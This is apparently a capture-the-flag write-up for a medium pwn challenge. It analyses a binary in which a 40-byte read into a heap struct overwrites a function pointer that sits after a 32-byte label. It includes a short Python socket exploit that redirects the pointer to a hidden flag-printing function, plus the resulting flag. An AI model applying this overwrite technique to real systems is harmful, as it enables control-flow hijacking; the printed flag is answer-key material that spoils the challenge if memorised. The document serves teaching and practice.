# La Maquina de Carbon

**Category:** Pwn  
**Points:** 200  
**Difficulty:** medium  
**Date solved:** 2026-12-21  
**Connection:** nc chals.tropicalhunters.com 9018  

## Challenge statement

Chispa and Sloty reach the hill and find Krampus' machine, the one that swaps good gifts for coal, running inside a cabin with no visible off switch. It only exposes a small panel that asks for a new label and nothing else, but the reindeer swear that feeding it a label longer than it expects confuses the machine into doing something it should not. Connect over the network, convince it to shut down, and bring back whatever it leaves behind when it stops.

## Status

Solved. Full technical write-up below.

## Analysis

The attached `maquina-de-carbon` binary is a statically linked, not stripped
x86-64 ELF (`EXEC`, no PIE). The flow in `main` is:

```c
struct { char etiqueta[32]; void (*accion)(void); } *maq = malloc(0x28); // 40 bytes
maq->accion = modo_carbon;        // default function pointer, offset 0x20
memset(maq, 0, 0x20);             // clears only the 32-byte label area
strcpy(maq->etiqueta, "etiqueta por defecto");
puts("Maquina de carbon de Krampus.");
printf("Nueva etiqueta para la maquina: ");
leer_exacto(maq, 0x28);           // reads exactly 40 bytes from stdin
maq->accion();                    // calls whatever is at offset 0x20
```

`leer_exacto` loops on `read()` until it has filled exactly the requested
size, with no bound tied to the 32-byte label: it reads the full 40-byte
chunk every time, label included. Since the function pointer lives right
after the label inside that same 40-byte heap chunk (offset 0x20), any input
of 40 bytes overwrites it completely, not just the label, a classic
heap/struct function-pointer overwrite reachable purely from the "new label"
prompt, no stack overflow involved (`GNU_STACK` is RW only, non-executable,
and irrelevant here anyway).

The binary ships a second unused function, `apagar_maquina` (resolved via
`nm`/`objdump` since the binary is not stripped), that `fopen`s `flag.txt`
or `/app/flag.txt`, `fgets`-loops it and `fputs`-prints it to stdout, exactly
the behaviour the challenge asks for ("convince it to shut down and bring
back whatever it leaves behind"). It is never called by normal execution,
so the goal is to redirect the pointer at offset 0x20 to its address instead
of `modo_carbon`.

## Exploitation

```python
import socket, struct, time

# bytes 0-31: label content, irrelevant; bytes 32-39: new function pointer,
# little-endian address of apagar_maquina as found with `nm maquina-de-carbon`
payload = b"A" * 32 + struct.pack("<Q", 0x1013860)

s = socket.create_connection(("chals.tropicalhunters.com", 9018), timeout=15)
s.recv(4096)                 # banner + prompt
s.sendall(payload)
time.sleep(1)
print(s.recv(4096).decode())
```

Sending exactly 40 bytes where the last 8 are the address of
`apagar_maquina` makes `main` call it instead of `modo_carbon`: it opens and
prints the flag file before the process exits.

```
== Unidad 1, Cabana Buenavista: maquina APAGADA ==
TH{heap_fp_apaga_el_carbon_68}
```

## Flag

```
TH{heap_fp_apaga_el_carbon_68}
```
